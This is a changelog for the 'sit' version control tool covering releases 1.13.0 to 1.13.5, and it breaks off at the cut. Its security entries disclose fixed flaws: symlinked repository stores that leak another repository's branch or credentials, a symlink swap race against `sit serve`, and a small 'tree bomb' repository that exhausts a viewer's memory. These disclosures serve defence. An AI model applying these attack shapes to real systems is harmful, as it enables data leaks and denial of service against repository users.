# Changelog

Format: [Keep a Changelog](https://keepachangelog.com/en/1.1.0/).

## [Unreleased]

## [1.13.5] — 2026-12-20 — cyrius 6.7.24: reads and writes several times faster, sankoch's new names

A toolchain and dependency refresh, taken now because thoth is moving to cyrius 6.7.24 and vendors `dist/sit-read.cyr`. cyrius goes from 6.7.18 to 6.7.24, the last 6.7, and cmdit from 1.5.0 to 1.5.1. sankoch 2.9.0 renamed its error codes, so sit names five of them differently. Nothing else in sit's code changed: no on-disk change, no wire change, no new surface. All six of sit's open upstream asks arrive with it.

### Breaking, for a consumer of the bundles

- **`dist/sit.cyr` and `dist/sit-read.cyr` need sankoch 2.9.0 or later**, so cyrius 6.7.19 or later. They name `SANKOCH_ERR_OUTPUT_LIMIT` and `SANKOCH_ERR_BUFFER_TOO_SMALL`, which an older stdlib does not define. A consumer that vendors its own sankoch (thoth, `sankoch-zlib.cyr`) moves that copy too.
- **`mmap` is no longer in either `.deps`** or in the bundles' include block: `lib/io.cyr` includes `lib/mmap.cyr` since cyrius 6.7.19. Listing it still does no harm.

No sit symbol was added, removed or renamed.

### Changed

- **cyrius 6.7.18 → 6.7.24.** The folded layers:

  | layer | 6.7.18 | 6.7.24 |
  |---|---|---|
  | sankoch | 2.8.9 | 2.10.2 |
  | patra | 1.16.6 | 1.17.3 |
  | sigil | 3.13.15 | 3.14.9 |
  | sandhi | 1.13.7 | 1.14.10 |
  | bayan | 1.11.1 | 1.11.7 |
  | sakshi | 2.5.10 | 2.7.1 |
- **cmdit 1.5.0 → 1.5.1.** Nothing sit prints changes. In a checkout that built an earlier version, delete `cyrius.lock` (untracked) and `lib/unicode/` before the first build: `cyrius deps` keeps cmdit's old commit pin and refuses files the new pin no longer vendors.
- **sankoch's error codes by their new names**, in `_obj_fail_inflate`, `obj_inflate_fl` and `_db_object_inflate_reuse`. No value, sign or meaning moved (see *Verified*).
- **A new `objects.patra` or `index.patra` is owner-only (0600).** patra 1.17.0 creates a database so; it was 0644 under the umask. An existing one keeps its mode, except `objects.patra` when `sit gc` rewrites it. Another account could never use a 0644 store through sit, which opens it read-write, so what changes is copying: a backup or `cp -r` of `.sit` run as another user now needs a `chmod` first. Refs, logs and packs are as before.
- **Plain-HTTP `sit serve`**, through sandhi 1.14:
  - a chunked request body is read, where it was refused with 501. The `--tls` loop, sit's own, still refuses one;
  - a malformed `Host`, and a transfer coding that cannot be framed, are answered 400 (they were served, and 501);
  - a peer that connects and sends nothing is dropped after 30 s. It held the server, which takes one connection at a time, for 60.
- **`http://010.0.0.1/` is refused** as a remote. A leading zero in an IPv4 literal was read as decimal, where other parsers read octal.

### Fixed — through the dependencies

- **`owl` and `ssh` no longer inherit the open stores (P7).** Every patra descriptor is close-on-exec. The `owl` that 1.13.4's `sit owl-file` starts holds `objects.patra` open read-write; 1.13.5's does not.
- **A page that cannot be written fails its statement (L12)**, and opening a store keeps no memory (S5, patra's part): patra 1.17.0.
- **A `DELETE` or `UPDATE` by path uses the index, and a transaction logs only pages that existed before it**: patra 1.17.1. [Architecture 009](docs/architecture/009-patra-delete-scans-wal-syncs-per-page.md) has both measured.

### Security — through the toolchain

- **Ed25519 signing and key generation no longer branch on secrets**, and a private-key PEM is decoded without secret-indexed tables (sigil 3.14.1). `sit commit -S`, `sit tag -s` and `sit key generate` use the first, and `sit serve --tls` with a PEM key the second.
- **X.509 path building has a work limit** (CYRIUS-2026-0052), and refuses a CA without keyCertSign, a CA-flagged leaf, a repeated extension and an RSA key under 1,024 bits. Only `http.sslVerify` (opt-in) builds a path.

### Performance

CPU time of the whole command, minimum of alternating runs. Both are DCE builds, on the same day and host (load 3 to 6 on 16 cores). The files are cyrius's tree, 4,454 of them. Snapshot: [`docs/benchmarks/2026-12-20-v1.13.5.md`](docs/benchmarks/2026-12-20-v1.13.5.md).

| | 1.13.4 | 1.13.5 | |
|---|---:|---:|---:|
| `status`, git repository, clean | 3,287 ms | 699 ms | 4.7× |
| `diff`, git repository, 36 changes | 3,390 ms | 726 ms | 4.7× |
| `log --oneline`, git repository, 3,527 lines | 243 ms | 60 ms | 4.1× |
| `status`, sit repository | 594 ms | 192 ms | 3.1× |
| `fsck`, sit repository | 8,123 ms | 1,486 ms | 5.5× |
| `add .`, all new | 8,035 ms | 2,889 ms | 2.8× |
| `add` of one 1 MiB text file | 154 ms | 71 ms | 2.2× |
| `clone` (file://) | 11,718 ms | 2,006 ms | 5.8× |
| `gc` | 18,166 ms | 5,685 ms | 3.2× |

- **A clone's wall time fell from 47 s to 2.2 s on the SSD**: the transaction that stores its objects synced once per page.
- **The DCE binary is 1,238,272 bytes** (2,321,088 at 1.13.4). Zero-initialised globals are no longer in the file, and dead globals and strings are dropped.

### Verified

- **The codes.** 9,120 zlib streams through both sankochs: valid, damaged, cut, with bytes after them, and past the buffer, the ratio and the 16 MiB ceiling. Every return code is the same, and so is every byte left in the buffer. sit reads the header of an object that did not fit out of those bytes. The new `test_1135_inflate_codes` holds a short buffer, an object past 16 MiB and a damaged one to their own reports, and passes on 1.13.4 as well.
- **The compressed bytes are not the same as 1.13.4's.** Over four kinds of input at 14 sizes across the 1 MiB block boundary, levels 1 and 6, a stream is 0 to 5% smaller and never more than 0.01% larger. Object ids do not depend on it. Pack names do.
- **Each build reads what the other wrote**: a 4,454-file, three-commit repository written by each, loose and packed by the other, with the same tree ids and a clean `fsck`. Commits signed by each verify under the other. Each clones from and pushes to the other's `sit serve`.
- **The same output on real repositories.** 18 commands, refusals included (`status`, `diff`, `log` in four forms, `show`, `blame` and `fsck` among them), on copies of cyrius, sit, thoth, vidya, sankoch and sigil, clean and with 36 changes, and on the four sit repositories: 288 of 288 identical. So are, dates and commit ids aside, a 310-byte path, a read-only store, an unreadable one, and damaged and truncated ones.
- **Unit 926** (900 at 1.13.4), **integration 1,243, fuzz 29 harnesses**, plain and under `CYRIUS_POISON`, with identical poison A/B output. Lint, vet and `cyrius deps --verify` are clean. CI's smokes pass, http, https and signed commits included; its ssh one was not run here.
- **Builds:** x86_64, aarch64 and `--agnos`, DCE included. Under qemu the aarch64 build passes the 926 unit assertions, and its `status`, `diff`, `log`, `show` and `fsck` match x86_64's. The AGNOS build was not run.
- **Downstream:** scratch copies of owl and thoth, moved to cyrius 6.7.24, build against the new read bundle with the same three placeholder warnings as before. owl's 7 unit tests pass.

### Docs

- The roadmap drops the six upstream asks and 1.15.2, which waited for sankoch's match-finder. The 1.13.x closeout moves to 1.13.6 and takes two older defects found here: `sit fsck` calls a store it cannot open sound, and `sit gc` resets `objects.patra`'s mode.

## [1.13.4] — 2026-11-11 — what the 1.12.2 audit left partly fixed

A security patch. It closes the four findings [the 1.12.2 audit](docs/audit/2026-10-20-1.12.2-audit.md) left partly fixed or deferred (S3, X2c, L5, and sit's part of S5), and records a decision on the roadmap's fifth 1.13.4 item. Nothing changes in the on-disk format, the wire protocol's requests or the public API. The toolchain stays at cyrius 6.7.18. [The audit note](docs/audit/2026-11-11-1.13.4-audit.md) has the review, and [architecture 010](docs/architecture/010-repos-requests-pinned-to-descriptors.md) the one non-obvious constraint the S3 fix adds.

### Security

- **`sit serve --repos` serves a request through the directory it checked (S3, MEDIUM).** Since 1.12.2 a kept repository's path was checked on every request, but the request then opened the store, the lock and the refs by path. So a symlink swapped in between still reached outside `<dir>`. A racer that exchanges `<dir>/team` with a link to another repository (`renameat2`, 300 rounds) saw that repository's tip in 119 refs answers and pushed 35 branches into it. Now each request walks `<name>` from `<dir>`'s descriptor a segment at a time with `openat(O_NOFOLLOW | O_DIRECTORY)`, then `.sit` the same way, and checks `.sit/HEAD` with `fstatat`. Every file the request touches is then reached through `/proc/self/fd/<n>` for those two directories. The same racer gets 0 and 0. A kept repository must still be the same two directories, by device and inode, or it is closed and opened afresh. Where `/proc/self/fd` cannot reach below a directory descriptor (no `/proc`, AGNOS, macOS), `--repos` says so at start and checks paths per request, as 1.12.2 did.
- **A served ref never moves onto a hole (X2c, MEDIUM).** A push spans requests, and the ref moves in the last one. So a `sit fsck --prune` between two of them deleted objects that had arrived but that no ref named yet, and the server then moved the ref onto the hole. Every later clone of that branch failed. A client that never sent a tree or a blob did the same. `serve_handle_put_ref` now runs git's `check_connected`: everything the new tip reaches must be in the store, down to what the server's refs already reach (`connected_in_db`), or the update is refused with 409 and a `missing objects` body. The walk orders commits by committer date, as git's `limit_list` does, so a branch forked from old history stops where the refs' history meets it. A commit's tree is checked against its parents', so a commit that changes one file reads one path of trees. An absent tip is the same 409, not a 400. Connectivity is checked before the fast-forward walk, which would read a hole as divergence, and the two share its 60 s budget (then 503). A 1.13.4 client says `server rejected ref update: it lacks objects this history reaches; push again`. An older one reads the 409 as non-fast-forward.

### Fixed

- **Reflogs past 64 MiB (L5).** Every reflog reader took the whole log through `read_file_heap`, whose 64 MiB cap made a longer log unreadable. `sit reflog` printed nothing, `HEAD@{1}` was "no object matches", and `reflog expire` expired 0 entries, though it is the one command that would shrink such a log. `fsck --prune` refused while the log existed (1.12.2). Logs are now read a chunk at a time: forward to count, collect fsck's roots and rewrite, and backward, newest first, for `@{n}`, `@{<time>}` and `sit reflog`. `reflog expire` and `reflog delete` stream the kept lines through `<log>.lock`, fsync and a rename, and write nothing when nothing would go. A single line may be up to 64 MiB, past which the read fails rather than skipping it. The in-memory `_in_buf` functions the tests and the fuzz harness drive now run the same readers over a buffer.
- **`patra_init` once per process (S5, sit's part).** Every store and index open called it. Each repeat bump-allocated a fresh 4,112-byte TLS block that is never returned, and re-created patra's mutexes and SQL scratch. `store_patra_init` calls it once, behind a flag of sit's own: `patra_initialized()` needs patra 1.16.1 or later. A `sit_repo_open` + `sit_repo_status` alternating between two repositories kept 7,872 B per call, and now keeps 3,504 B. patra's part (the WAL path `patra_open` keeps) stays filed on patra.

### Decided

- **Links below a real store are read as git reads them.** A `.git/` whose `refs` and `objects` are links into another repository is read, as git reads it. `git-new-workdir` makes that shape, `objects/info/alternates` reaches as far on purpose (ADR 0011), and sit only ever reads a `.git/` repository. A `.sit/objects.patra` linked out does not open already. Recorded in ADR 0003's 1.13.4 amendment, and listed under the roadmap's closed decisions.

### Changed

- `_write_replace` (util.cyr) is split into `_replace_open` and `_replace_close`, so a writer can stream into the lock file. `sf_write_atomic` behaves as before.
- Removed: `_reflog_line_start`, `_reflog_line_starts`, `_reflog_write_kept`, which had no caller left.

### Numbers

| | 1.13.3 | 1.13.4 |
|---|---:|---:|
| `--repos` swap race, 300 rounds: refs answers with the outside tip, branches written outside | 119, 35 | 0, 0 |
| `--repos` GET `/refs` on a three-segment name, 3,000 requests (three alternating runs) | 169.6 µs | 176.3 µs |
| push over http, 300-commit fixture: first push, incremental, branch forked 290 commits back | 0.42, 0.375, 0.372 s | 0.54, 0.371, 0.376 s |
| a 70 MiB reflog: `sit reflog`, `reflog delete`, `reflog expire`, `fsck --prune-now` | nothing / refused | 0.45, 0.71, 0.57, 0.60 s |
| a 70 MiB reflog: `HEAD@{1}`, `reflog -n 1` (the tail only) | "no object matches" | ~1 ms |
| read API, `sit_repo_open` + `sit_repo_status` over two repositories, bump heap kept per call | 7,872 B | 3,504 B |

The first push's 0.12 s is the check of all 1,506 objects. Snapshot: [`docs/benchmarks/2026-11-11-v1.13.4.md`](docs/benchmarks/2026-11-11-v1.13.4.md).

### Verified

- **Unit:** 900 assertions (816 at 1.13.3). New: `test_1134_hardening` covers the client's hole test, the walk's date order and heap, the base-tree seek, the chunked readers against the in-memory ones at every chunk size from 1 byte up, the streamed rewrites, and `patra_init` once. `test_1134_repos` covers the `.sit` pin in `sit_abs` and both resolvers, by path and through descriptors.
- **Integration:** sections 54 (a served ref onto a hole, including the prune between requests), 55 (a 65 MiB reflog through every reader and `fsck --prune`) and 56 (the swap race, `swap_race.py`). Against the 1.13.3 binary, 54 fails 6 of 10, 55 fails 8 of 9 and 56 fails its race.
- **Fuzz:** `fuzz_rlog_readers` (the readers' line invariants, forward against backward) and `fuzz_conn_scan` (the base-tree seek and the committer date over random tree-shaped bytes).
- **Builds:** x86_64, aarch64 and `--agnos`, DCE included. Not built for macOS here: this toolchain has no macOS target, and the new descriptor code is behind `#ifdef CYRIUS_TARGET_LINUX` / `#ifndef CYRIUS_TARGET_MACOS`.
- **Downstream:** owl and thoth build against the new read bundle with the same three placeholder warnings as against 1.13.3's, and no bundled name added in 1.13.4 collides with either. owl's tests pass. thoth's pass except `a bundle matches its sum`, its checksum of the vendored copy, which fails for any new bundle.

## [1.13.3] — 2026-11-06 — sit sees a symlink on AGNOS and macOS

A security patch, found by thoth's hostile pass on a real AGNOS guest and its suite on a real Mac. Nothing changes on Linux, in the on-disk format, the wire protocol or the public API. The toolchain stays at cyrius 6.7.18, and cmdit 1.5.0 is the latest.

### Security

- **Every symlink guard in sit was off on AGNOS (MEDIUM).** `path_is_symlink`, `path_lstat_kind` and `path_lstat_mode` used the symlink-following `stat#33`, on the belief that AGNOS had no lstat. It has had `lstat#102` since agnos 1.56.53. So on AGNOS 1.13.1's and 1.13.2's fixes did nothing: `.git -> ../v/.git` printed the other repository's branch and status, a linked HEAD was followed, `sit_diff_path` read through a tracked link, and the `sf_*` wrappers wrote through planted links. All three now ask lstat.
- **A FAT or exFAT volume stays readable.** `lstat#102` is ext2-only and answers -1 there, so the helpers fall back to `stat#33`, where no link can exist. Without that, a repository on such a volume would read as absent.
- **Every symlink guard in sit was off on macOS too (MEDIUM).** The lstat helpers passed Linux's `AT_FDCWD` (-100) and `AT_SYMLINK_NOFOLLOW` (256) to Darwin's `fstatat64`, which wants -2 and 0x20. Every call failed with EBADF, and `path_is_symlink` read that as "not a link". `path_is_absent` read it as "something is there", and `path_lstat_kind` as absent. Each target now has its own values, in one place.

### Verified

- On a real guest, through thoth 0.55.3's hostile pass, agnos 1.57.17: a `.git` link out of the directory is refused, a linked HEAD is refused, a tracked link's diff shows its target, and an honest repository at `$PWD` still reads. With the lstat call reverted, the same scenarios leak.
- On a real Mac, Apple Silicon: thoth 0.55.3's suite refuses a `.git` link out of the directory, which 1.13.2's read bundle did not. sit's own 816 unit tests pass there, and `sit status` refuses the link.
- **Integration section 53.** The read bundle asks `lstat#102`, no guard falls back to the following stat itself, Darwin gets its own `at` values, and sit builds `--agnos`. A host cannot run the AGNOS arm: mirshi has no `lstat#102`.

## [1.13.2] — 2026-11-06 — the read API says why, `.gitattributes`, and the last read commands on `.git/`

Closes the five issues owl's P(-1) audit filed against sit on 1.13.0, and the roadmap's 1.13.2 slot. Nothing changes in the on-disk format or the wire protocol, and no existing public signature or return shape changes. The toolchain stays at cyrius 6.7.18. New: `src/git_attr.cyr`. ADR 0009 and ADR 0011 gain amendments, and [the audit note](docs/audit/2026-11-06-1.13.2-audit.md) records the findings.

### Added — the read API can say it has no answer

`sit_diff_path` had one success shape, so a consumer could not tell "no changes" from "no answer". Three additive names in `api.cyr` ([ADR 0009](docs/adr/0009-public-api-contract.md)'s amendment):

- **`sit_last_result()`**: why the last `sit_diff_path` or `sit_repo_status` has no answer. `SIT_OK`, `SIT_BUSY`, `SIT_HEAD_TOO_BIG`, `SIT_HEAD_MISSING`, `SIT_HEAD_CORRUPT`, `SIT_WORK_TOO_BIG`, `SIT_WORK_UNREADABLE`, `SIT_DIFF_TOO_BIG`, `SIT_NOT_COMPARABLE`, `SIT_TREE_TOO_BIG`. The calls still return 0, or an empty vec, so a consumer that does not ask sees what it always saw.
- **`sit_set_store_wait(ms)`**: how long a call waits for the store lock. 0 not at all, -1 no limit, 60 s by default.
- **`sit_set_diff_limit(max_bytes, max_lines)`**: the largest file `sit_diff_path` takes on, either side. A diff keeps about 160 bytes a line, so 16 MiB of newlines is 2.6 GB.
- **`sit_status_kind` gains 4, not compared**: a tracked file sit cannot tell about. `sit status` lists these under `Not compared`, and `sit diff` names them on stderr.

These are `sit_*` additions, which ADR 0009 and the roadmap's tiers put in a minor. They ship in this patch because it was cut as one. ADR 0009's amendment says so.

### Added — `blame`, `describe` and `merge-base` on a `.git/` repository

The last read-only commands that refused one. They open through `cli_read_repo`, at the repository's id width, in both object formats. [ADR 0011](docs/adr/0011-git-read-mode.md)'s amendment gives the detail.

- **`blame`** is `git blame --first-parent`. It finds its path through `tree_path_find` and skips a commit whose blob id matches its parent's.
- **`describe`** is `git describe --tags`: loose and packed tags of both kinds, a loose tag shadowing a packed one. It names the tag with the fewest commits in `<tag>..<commit>`, which git does not always do: git sorts candidates on interim depths and finishes the count only for the winner, so it printed `v8-11` here with `rel/v6` at 7.
- **`merge-base`** prints one base, on a criss-cross one of `git merge-base --all`.

### Added — `.gitattributes` in git read mode (`src/git_attr.cyr`)

`status`, `diff`, `sit_diff_path` and `sit_repo_status` compare a file as git does. git stores a `text` file with LF and cleans the worktree side first, so a CRLF working copy of an LF blob is clean; byte for byte, every line of it read as changed. Rules come from the root `.gitattributes`, each directory's on the way to the file, and `.git/info/attributes`. They resolve as `attr.c` resolves them: precedence, last line, macros and all. `text`, `crlf`, `eol` and `text=auto` follow `convert.c`, including `auto`'s refusal of a file that looks binary and of a blob already holding CRLF.

- Only bytes that differ reach it, so a clean tree reads no attribute file.
- **`filter`, `ident` and `working-tree-encoding` are not run.** Such a file is *not compared* when its bytes differ. A filter is a command the repository names, and a read-only view of a repository from anywhere does not execute one.
- Not read: the global and system attribute files, and `core.autocrlf` / `core.eol`.
- `_wildmatch` gains git's `[:class:]`, `^` and `\` escapes, since `[[:space:]]` is how an attribute pattern spells a space. Ignore rules get them too.

### Security

- **A small repository could exhaust a viewer's memory (HIGH).** To diff one path, `sit_diff_path` flattened all of HEAD on a never-freed heap, and a tree repeating one subtree costs almost nothing to store. A 200 KB `.git` took owl to 1.7 GB, and at the 2M-entry cap to out of memory, just by viewing a file in it. It now reads one tree per path component (`tree_path_find`).
- **`flatten_tree` is bounded in bytes.** `_TREE_MAX_NODES` bounded entries, not bytes, and a path can be 65 KB. The walk now also stops at 256 MiB, inside a tree as well as between trees (`_TREE_MAX_BYTES`), which is about a million real files, and frees each tree it reads. `sit_repo_status` fails closed with `SIT_TREE_TOO_BIG`, and `sit status` exits 1, where every file came back as new. A commit whose tree went over is remembered, so a consumer polling status pays once (audit G4).
- **A read-only view could be hung, and wrote to the repository it viewed (MEDIUM).** The read API waited without limit on the store lock, and `flock` needs only read access, so anyone who could read a shared repository could hang every viewer of it. The wait now ends, and a read-only view no longer creates `.sit/objects.flock`.
- **`sit_diff_path` followed a tracked symlink (MEDIUM).** A link retargeted in a worktree read the file it pointed at, wherever that was, into the caller's diff. A symlink's side is now its target, as git stores it.
- **`sit blame` printed an author's bytes raw.** An escape sequence in a `.git/` author reached the terminal. It goes through `write_sanitized` now, as `log` and `show` do.

### Fixed

- **"Could not read it" is no longer an answer (MEDIUM).** Each of these came back as if it were the truth:
  - A HEAD blob over 16 MiB, missing or corrupt read as absent, so `sit_diff_path` marked every line of an unchanged 23 MB file as added. It is now `SIT_HEAD_TOO_BIG`, `_MISSING` or `_CORRUPT`, and the reason is recorded where it is known (`obj_fail_note`).
  - A diff past its budget returned 0, the same as no changes. It is now `SIT_DIFF_TOO_BIG`.
  - A worktree file that could not be read was deleted, with every line removed. It is now `SIT_WORK_UNREADABLE`, and `SIT_WORK_TOO_BIG` over 64 MiB. A closed parent directory counts too: `path_is_absent` is 1 only for `ENOENT` / `ENOTDIR`.
  - `sit status` called a file it could not compare modified. An unchanged file over 16 MiB is now *not compared*. A different size is still modified, read from the object's header without inflating it, through a delta chain included. A sit repository hashes the file and has an exact answer at any size.
- **A pack directory past about 10,000 entries read every packed object as missing.** Its listing buffers grew one at a time on a shared count of tries. They now double together. A pack entry over the 16 MiB ceiling is also refused before its buffer is allocated.
- **`dist/sit-read.cyr` referenced `commit_tree_hex`, which it did not define** (1.7.6 to 1.13.1). The function moved to `commit.cyr`, so every consumer build is back to the three documented warnings.
- **`sit blame` printed a last line with no newline as empty.** It took the length word of a `split_lines` record raw, with its no-EOL flag.
- `commit_tree_hex`, `commit_parents_of` and `_blame_author_of` free the commit they read, and `commit_tree_entries` now shares `commit_tree_hex`'s parse.

### Performance

Measured on the release binary and the `read_result_probe` / `api_heap_probe` builds of the read bundle.

| | 1.13.1 | 1.13.2 |
|---|---:|---:|
| `sit_diff_path`, tree bomb N = 100 (200 KB `.git`), peak RSS | 1,731 MB (owl) | 5.2 MB |
| `sit_diff_path`, tree bomb N = 2,000, peak RSS | out of memory | 5.2 MB |
| `sit_diff_path`, real 100,000-file tree, heap kept per call | 31,955,208 B | 200 B |
| the same, RSS grown over 3 calls | 108 MB | 0 |
| `sit status`, tree bomb N = 100 | 42.7 s | 0.8 s, refused |
| three `sit_repo_status` calls on a bomb, peak RSS | 3.3 GB (audit G4) | 267 MB |
| `sit blame`, 10,000-file tree, 41 commits (identical output) | 4,187 ms | 36 ms |
| `sit status`, real 100,000-file tree | 2,333 ms | 2,324 ms |
| `is_ignored`, 10 / 50 patterns, paired runs | 8.66 / 43.0 µs | 8.55 / 42.6 µs |

### Changed

- The default wait on the store lock through the read API is 60 s, where it had no limit. Set it with `sit_set_store_wait`.
- A file in `.git/` read mode whose bytes differ only by what `.gitattributes` normalizes is clean. It was modified.
- **The roadmap.** The 1.13.2 slot is done and deleted, as is G4 from 1.13.3. What a real tree keeps per status call, ~50 MB at 100,000 files, stays with 1.16.2's arena.

### Not closed

- `core.autocrlf`, `core.eol` and the global attribute files are not read, so a repository relying on those still shows a CRLF working copy as changed.
- A file over 16 MiB of unchanged size cannot be told from a same-size edit in a `.git/` repository: sit computes no SHA-1 (ADR 0011). It reads as not compared until 1.14.0's DIRC reader gives status git's stat data.
- `describe`'s tie between two candidates at one count goes to sit's rule, not git's commit date, and two annotated tags on one commit go by name, not tagger date.

### Tests

- **Integration sections 49–52**, 108 assertions. 49 compares what every probe build leaves undefined against architecture 006's table, per bundle. 50 runs the issues' repros through `read_result_probe.cyr`, a new probe against the shipped read bundle. 51 covers `.gitattributes`, hostile files included (a symlink, a FIFO, one past its size). 52 covers the three commands, and that a `.git/` repository is byte-identical afterwards.
- **`gitattr_diff.py`**: random rules, blobs and working copies, with git's `status` as the expected answer. 4,000 rounds, 36,469 files, 2,852 of them differing only until cleaned, 0 mismatches. It found the macro-precedence bug on the way, and 1.13.1 fails it within a dozen rounds.
- **`readcmd_diff.py`**: random histories of merges and tags, in SHA-1 and SHA-256, loose and packed, against `git blame --first-parent --porcelain`, `git merge-base --all` and `git rev-list`. 1,200 rounds, 13,990 checks, 0 mismatches.
- **`test_1132_gitattr`, `test_1132_obj_fail`** (70 assertions) and **`fuzz_gitattr`** (200,000 rounds).
- 816 unit / 1215 integration / 27 fuzz, and unit plus fuzz under poisoned allocators, A/B identical. owl and thoth build against the new bundle with one warning fewer and no symbol collision.

## [1.13.1] — 2026-11-06 — a repository stays where sit stands

A security patch, from a review of commandress on 1.13.0. commandress's `vcs` segment runs `sit status` in whatever directory a prompt is in and sees only its stdout, so the rule has to be sit's. Nothing changes in the on-disk format, the wire protocol or the public API's signatures. The toolchain stays at cyrius 6.7.18. [ADR 0003](docs/adr/0003-no-upward-repo-discovery.md) gains an amendment.

### Security

- **`sit status` showed the branch of another repository (LOW).** `.git -> ../victim/.git`, or a `.sit/HEAD` linked to `../../victim/.git/HEAD`, printed `On branch <the other repository's branch>` in any directory, and so in a prompt, for any repository the directory could name a path to. A file with no `ref: refs/...` line showed `(detached)`, so what leaked was a ref name, not file content.
- **Every other command reached through a linked `.sit` too (MEDIUM).** Each gated on `sf_exists(".sit/HEAD")`, which follows a link, and `sit remote` had no gate at all. So `sit remote list` printed the other repository's URLs, credentials included, `sit add` staged into it, `sit init` reinitialized it, and `sit serve` served it. A ref write refused (`_sf_parent_symlink`), so `commit` stopped there, after writing its objects.
- **The refusal.** Every command that opens a repository now refuses, through `cli_read_repo` or the new `cli_sit_repo` / `cli_store_refused`, as does `sit_repo_open`:
  - a `.sit` or `.git` symlink that does not stay in the directory: absolute, with a `..` component, or through a further link (`link_text_stays_below`, `_store_link_leaves`);
  - a symlinked HEAD whose text is not a ref name.

  A refused command exits 1 and says why, and `sit_repo_open` returns 0.
- **A symlinked HEAD is never followed** (`_head_ref_at`). Its text is the ref name, under the checks a `ref: ` line passes, which is how git reads one (`validate_headref`). `HEAD -> refs/heads/x`, with `x` linked to another repository's HEAD, showed that repository's branch while looking like a ref.

### Breaking

- **A `.sit` or `.git` symlink that leaves the directory no longer reads.** That includes Android `repo` checkouts (`.git -> ../../.repo/projects/...`): the shape cannot be told from the attack, and there is no allow-list (ADR 0003 rejected `safe.directory`). To migrate, move the store into the directory, or link it from inside. A symlinked working directory is unaffected, as is a link that stays inside the directory.

### Fixed

- **`.git/HEAD -> refs/heads/main` read as `(detached)`.** git's `core.preferSymlinkRefs` form now reads as the branch it names, as git reads it.

### Not closed

- **Links below a real store.** A `.git/` directory with `refs` and `objects` linked out reads the other repository, and `sit status` lists its tracked paths as `deleted:`, as git does. `git-new-workdir` makes this shape, so a refusal needs its own decision. It is on the roadmap (1.13.3), and ADR 0003's amendment gives the detail.

### Changed

- `sit fetch`, `pull` and `push` say `not a sit repository (run 'sit init')`, as every other command does. They left off the hint.
- **The roadmap's slots shift.** This fix takes 1.13.1: the `.git/` read commands are 1.13.2, the audit hardening 1.13.3 and the closeout 1.13.4.

### Tests

- **Integration section 48**, 263 assertions. Nine ways out are refused, each checked for its exit status, its reason and no leaked name. Every command in the usage table then refuses a linked store and a linked HEAD, so a new command is covered the day it lands, and the other repository is compared byte for byte afterwards. `sit_repo_open` and `sit serve` refuse too. What must keep reading is pinned as well: a symlinked working directory (through the API by its linked path as well), a link inside the directory on both backends, a symref link compared with git, and the `gitdir:` forms. 122 of the 263 fail on a build of 1.13.0.
- **`test_1131_link_text`** (14 assertions) and **`fuzz_link_text`** (300,000 rounds), which checks each verdict against a second reading of the text.
- 746 unit / 1107 integration / 26 fuzz. Replayed through a real `cmdrs` prompt: no branch in a refused directory, and the branch as before through a symlinked working directory.

## [1.13.0] — 2026-10-30 — git's revisions, `log -- <path>`, and `sit add .`

The 1.13.0 minor: the gaps a git user hits on day one. Each new form is checked against git itself, in SHA-1 and SHA-256 repositories, loose and packed. The toolchain stays at cyrius 6.7.18. New: [ADR 0018](docs/adr/0018-object-writes-in-batches.md) and [architecture 009](docs/architecture/009-patra-delete-scans-wal-syncs-per-page.md).

### Added — revision syntax, wherever a commit or an object is named

Read once, in `resolve_hash` (`rev_resolve`, `refs.cyr`), so `log`, `show`, `diff`, `reset`, `merge`, `merge-base`, `cherry-pick`, `revert`, `rebase`, `tag`, `describe`, `cat-file`, `owl-file` and `verify-commit` all take it, on both backends:
- **`<rev>~<n>`**: n first parents back. A bare `~` is `~1`.
- **`<rev>^<n>`**: the n-th parent of a merge. A bare `^` is `^1`, and `^0` is the commit itself.
- Suffixes chain left to right (`HEAD~2^2~1`), each applied to a commit, so an annotated tag is peeled first.
- **`<rev>:<path>`**: the blob or tree at that path in the revision's tree, or in a tree.
  - `HEAD:` is the tree itself.
  - One trailing `/` is allowed after a directory; an empty component (`a//b`, a leading `/`) matches nothing.
  - A path starting with `./` or `../` is normalized as git does. sit always runs at the worktree's root, so `./` is the root.
- `:` splits at its first occurrence outside `{…}`, so `main@{2026-10-01 10:00}:a.txt` works.
- A ref name cannot hold `~`, `^` or `:` (`refname_valid`), so the syntax never shadows a ref.
- A count is at most nine digits, and a `~` walk is bounded like `log`'s (`SIT_MAX_COMMIT_WALK`).
- **Upper-case ids (G7).** `sit cat-file 12FA6B69` finds the object, as git folds case. A ref is still looked up under the name as typed, first.
- **A bare `@{N}` (G8)** reads the current branch's log, or HEAD's when HEAD is detached, as git does; the log need not exist for `@{0}`. The roadmap said HEAD's log; git uses the branch's, and the differential follows git. Also as git reads them:
  - `<ref>@{0}` of an empty log is the ref's own value;
  - `<ref>@{N}` of a log of exactly N entries is the oldest entry's old value (what `reflog expire` leaves behind), unless that is the creation zeros.

Not read, and refused as any unknown revision is: `^{<type>}`, `@` alone, `:<path>` (the index), `:/<text>` and `^-<n>`. They are listed under "On request" on the roadmap.

### Added — `sit log [<rev>] [--] <path>...`

Paths limit `log` to the commits that change them against their first parent: those whose entry at a path (a file's blob, a directory's tree, or none) differs from the parent's. That is what `git log --first-parent -- <path>` lists, without following renames.
- **Matching:**
  - A directory covers what is under it, and `.` covers the whole tree.
  - An empty tree counts as nothing there, as in git.
  - A root commit or a shallow boundary is compared with nothing.
  - A pattern (`*`, `?`, `[`) is refused rather than matched as nothing, and so is a path that leaves the repository.
- **Arguments are read as git reads them:**
  - Before `--`, the first argument may be the revision, and the rest must be paths in the working tree.
  - A name that is both a revision and a path is refused as ambiguous.
  - After `--`, every argument is a path, so `sit log -- deleted.txt` works.
  - `--graph` takes no paths.
- **Cost.** Each commit reads one tree per path component (`tree_path_find`, `tree.cyr`), never its whole tree, and the parent's commit object is read once, for both its tree and the next step. On a 3,000-commit history:
  - `log --oneline -- .` costs what `log --oneline` does (113 ms);
  - a path three levels deep costs 163 ms.

Through 1.12.3 a path was read as a ref: `sit log a.txt` said "cannot resolve 'a.txt'".

### Added — `sit add <dir>` and `sit add .`

A directory, or `.` for the whole worktree, is staged as git 2's `git add <dir>` stages it:
- every file under it that the working-tree walk keeps (`.sitignore`, nested files and `!` re-includes applied; every file with `-f`);
- every tracked file under it that is still a file, even when it is ignored;
- the removal of tracked files under it that are gone, printed as `removed <path>`.

The roadmap asked only for the files. Without the removals, `sit add . && sit commit` would keep files the user had deleted.

An ignored directory is refused (`-f` overrides). A symlink, a name sit cannot track, or a file past 16 MiB under the directory fails the add, with each one named before "nothing was staged". Since 1.12.1 the explicit-path form stopped at the first such path; now it names them all too. The output is in path order.

### Changed — `sit add` of many files

10,000 small files, on an SSD (ext4) at load 10–11:

